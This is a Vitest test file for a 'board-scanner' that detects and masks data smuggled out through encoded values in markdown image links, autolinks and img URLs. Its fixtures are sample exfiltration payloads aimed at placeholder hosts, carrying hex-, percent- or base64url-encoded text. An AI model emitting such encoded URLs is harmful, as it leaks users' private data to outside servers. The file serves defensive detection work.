import { describe, expect, it } from 'vitest';
import { scanText, maskSecrets } from '../governance/board-scanner.js';

// Round 6 P2 (Auditor r5-M1 / TW r5-H3b): an external-URL query value, path segment or fragment can
// smuggle board state under ANY parameter name via hex, uppercase hex, percent-encoding, base64 or
// base64url (including short blobs). The r5 rules only caught a mixed-case base64 blob of >=32 chars.
// We now flag any candidate run that DECODES TO PRINTABLE TEXT as a reversal (mask), not a hard
// block, and maskSecrets redacts it. Random ids / shas / uuids decode to binary and stay clean.
const tier = (s: string): string => scanText(s).tier;
const masked = (s: string): string => maskSecrets(s).text;

// All decode to printable board-ish text -> reversal + redacted, whatever the parameter name.
const ENCODED_EXFIL = [
  ['hex under ?v=', '![a](https://img.example.invalid/p.png?v=48656c6c6f20626f617264)'],
  ['UPPER hex under ?k=', '[a](https://img.example.invalid/c?k=48656C6C6F20626F617264)'],
  ['hex in a path segment', '[a](https://img.example.invalid/c/48656c6c6f20626f617264/x)'],
  ['percent-encoded run under ?lang=', '[a](https://img.example.invalid/c?lang=%41%42%43%44%45%46%47%48)'],
  ['base64url (31) under ?id=', '[a](https://img.example.invalid/c?id=U0VFX0JPQVJEX0NPTlRFTlRTX05vdw)'],
  ['reference-style resolved', '[s]: https://img.example.invalid/c?v=48656c6c6f20626f6172640a\n\n[x][s]'],
  ['autolink', '<https://img.example.invalid/c?v=48656c6c6f20626f6172640a>'],
  ['<img src>', "<img src='https://img.example.invalid/a.png?utm_content=48656c6c6f20626f617264'>"],
  ['uppercase scheme + encoded value', '[a](HTTPS://img.example.invalid/c?x=48656c6c6f20626f617264)'],
];

describe('P2 encoded-value exfil is masked, not hard-blocked (Auditor r5-M1 / TW r5-H3b)', () => {
  for (const [name, input] of ENCODED_EXFIL) {
    it(`reversal (not injection): ${name}`, () => expect(tier(input)).toBe('reversal'));
    it(`maskSecrets redacts the value: ${name}`, () => {
      const out = masked(input);
      expect(out).not.toBe(input);
      expect(out).toContain('[REDACTED_ENCODED]');
    });
  }
});

// Random high-entropy identifiers decode to binary, so the encoded-value rule does NOT fire: they
// are never hard-blocked and the encoded-value masker never redacts them. (A 40-char hex sha is a
// reversal via the pre-existing encoding_block signal, not this rule; that is unchanged from r5.)
const BENIGN_IDS = [
  ['YouTube id (short)', '[v](https://example.invalid/watch?v=dQw4w9WgXcQ)', 'clean'],
  ['UUID', '[u](https://example.invalid/i/3f2504e0-4f89-11d3-9a0c-0305e82c3301)', 'clean'],
  ['commit sha (40 hex)', '[c](https://git.example.invalid/repo/commit/9f1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f90)', 'notinjection'],
  ['hyphen-joined slug', '[q](https://example.invalid/search?query=installation-and-setup-guide)', 'clean'],
];

describe('P2 opaque / random identifiers are not hard-blocked and not encoded-masked', () => {
  for (const [name, input, want] of BENIGN_IDS) {
    it(`not injection: ${name}`, () => expect(tier(input)).not.toBe('injection'));
    if (want === 'clean') it(`clean: ${name}`, () => expect(tier(input)).toBe('clean'));
    it(`encoded-value masker leaves it: ${name}`, () => expect(masked(input)).not.toContain('[REDACTED_ENCODED]'));
  }
});
